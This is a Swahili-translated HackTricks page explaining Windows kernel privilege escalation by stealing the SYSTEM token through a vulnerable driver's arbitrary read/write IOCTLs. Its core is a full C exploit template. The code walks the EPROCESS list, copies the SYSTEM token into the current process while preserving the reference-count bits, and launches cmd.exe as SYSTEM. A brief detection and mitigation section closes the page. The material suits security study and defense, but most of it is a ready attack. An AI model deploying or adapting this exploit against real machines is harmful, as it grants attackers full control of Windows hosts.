# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Uongezaji wa haki za EoP kwenye kernel ya Windows: Kuiba token kwa kutumia uwezo wa kusoma/kuandika kiholela kwenye kernel

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

Ikiwa kiendeshi kilicho hatarini kinaweka wazi IOCTL inayompa mshambulizi uwezo wa kusoma na/au kuandika kiholela kwenye kernel, kuongeza haki hadi NT AUTHORITY\SYSTEM mara nyingi kunaweza kufanikishwa kwa kuiba tokeni ya ufikiaji ya SYSTEM. Mbinu hii hunakili kielekezi cha Token kutoka EPROCESS ya mchakato wa SYSTEM hadi EPROCESS ya mchakato wa sasa.<sup>[[2]](#references)</sup>

Sababu ya kufanya kazi:
- Kila mchakato una muundo wa EPROCESS ambao una (miongoni mwa sehemu nyingine) Token (ambayo kwa hakika ni EX_FAST_REF inayoelekeza kwenye kipengee cha tokeni).
- Mchakato wa SYSTEM (PID 4) una tokeni yenye mapendeleo yote yaliyowezeshwa.
- Kubadilisha EPROCESS.Token ya mchakato wa sasa na kielekezi cha tokeni ya SYSTEM husababisha mchakato wa sasa kuendeshwa kama SYSTEM mara moja.<sup>[[1]](#references)</sup>

> Nafasi za EPROCESS hutofautiana kulingana na matoleo ya Windows. Zibaini kwa njia inayobadilika (kwa kutumia alama za urekebishaji) au tumia thamani thabiti mahususi kwa toleo. Pia kumbuka kuwa EPROCESS.Token ni EX_FAST_REF (biti 3 za chini ni bendera za hesabu ya marejeleo).

## <span class="translation-source-anchor" id="high-level-steps"></span>Hatua za jumla

1) Tafuta anwani ya msingi ya ntoskrnl.exe na ubaini anwani ya PsInitialSystemProcess.
   - Kutoka kwenye hali ya mtumiaji, tumia NtQuerySystemInformation(SystemModuleInformation) au EnumDeviceDrivers kupata anwani za msingi za viendeshi vilivyopakiwa.
   - Ongeza nafasi ya PsInitialSystemProcess (kutoka kwenye alama za urekebishaji/uchanganuzi wa nyuma) kwenye anwani ya msingi ya kernel ili kupata anwani yake.
2) Soma kielekezi kilicho kwenye PsInitialSystemProcess → hiki ni kielekezi cha kernel kinachoelekeza kwenye EPROCESS ya SYSTEM.
3) Kutoka kwenye EPROCESS ya SYSTEM, soma nafasi za UniqueProcessId na ActiveProcessLinks ili kupitia orodha iliyounganishwa mara mbili ya miundo ya EPROCESS (ActiveProcessLinks.Flink/Blink) hadi upate EPROCESS ambayo UniqueProcessId yake ni sawa na GetCurrentProcessId(). Hifadhi zote mbili:
   - EPROCESS_SYSTEM (ya SYSTEM)
   - EPROCESS_SELF (ya mchakato wa sasa)
4) Soma thamani ya tokeni ya SYSTEM: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Ondoa biti 3 za chini kwa kutumia maski: Token_SYS_masked = Token_SYS & ~0xF (kwa kawaida ~0xF au ~0x7 kutegemea build; kwenye x64 biti 3 za chini hutumika — maski 0xFFFFFFFFFFFFFFF8).
5) Chaguo A (la kawaida): Hifadhi biti 3 za chini kutoka kwenye tokeni yako ya sasa na uziunganishe na kielekezi cha SYSTEM ili kuweka hesabu ya marejeleo iliyopachikwa katika hali inayolingana.
   - Token yangu = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Andika Token_NEW tena kwenye (EPROCESS_SELF + TokenOffset) kwa kutumia uwezo wako wa kuandika kwenye kernel.
7) Mchakato wako wa sasa sasa unaendesha kama SYSTEM. Kwa hiari, anzisha cmd.exe au powershell.exe mpya ili kuthibitisha.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Msimbo bandia

Hapa chini kuna muundo wa msingi unaotumia IOCTL mbili tu kutoka kwa kiendeshi chenye udhaifu, moja ya kusoma baiti 8 kwenye kernel na nyingine ya kuandika baiti 8 kwenye kernel. Badilisha ili itumie kiolesura cha kiendeshi chako.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Offsets: Tumia `dt nt!_EPROCESS` ya WinDbg pamoja na PDB za lengo, au kipakiaji cha alama za wakati wa utekelezaji, ili kupata offsets sahihi. Usiweke thamani zisizobadilika bila kuchunguza.
- Maski: Kwenye x64 token ni EX_FAST_REF; biti 3 za chini ni biti za idadi ya marejeleo. Kuhifadhi biti za chini za awali kutoka kwenye tokeni yako huepusha kutolingana kwa idadi ya marejeleo mara moja.
- Uthabiti: Pendelea kuinua ruhusa za mchakato wa sasa; ukipandisha ruhusa za mchakato saidizi unaodumu kwa muda mfupi, unaweza kupoteza SYSTEM unapoisha.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Ugunduzi na upunguzaji wa hatari
- Kupakia viendeshi vya wahusika wengine ambavyo havijasainiwa au haviaminiki na vinavyotoa IOCTL zenye uwezo mkubwa ndilo chanzo kikuu cha tatizo.
- Orodha ya Kuzuia Viendeshi vya Kernel (HVCI/CI), DeviceGuard, na sheria za Kupunguza Eneo la Mashambulizi zinaweza kuzuia viendeshi vyenye udhaifu kupakiwa.
- EDR inaweza kufuatilia mfuatano wa IOCTL unaotiliwa shaka unaowezesha usomaji/uandikaji holela na ubadilishanaji wa tokeni.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [HTB Reaper: Kuvuja kwa mfuatano wa fomati + BOF ya stack → ROP ya VirtualAlloc (RCE) na wizi wa tokeni ya kernel](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Utengenezaji wa Exploit za Windows Kernel (mifano ya kuiba tokeni)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
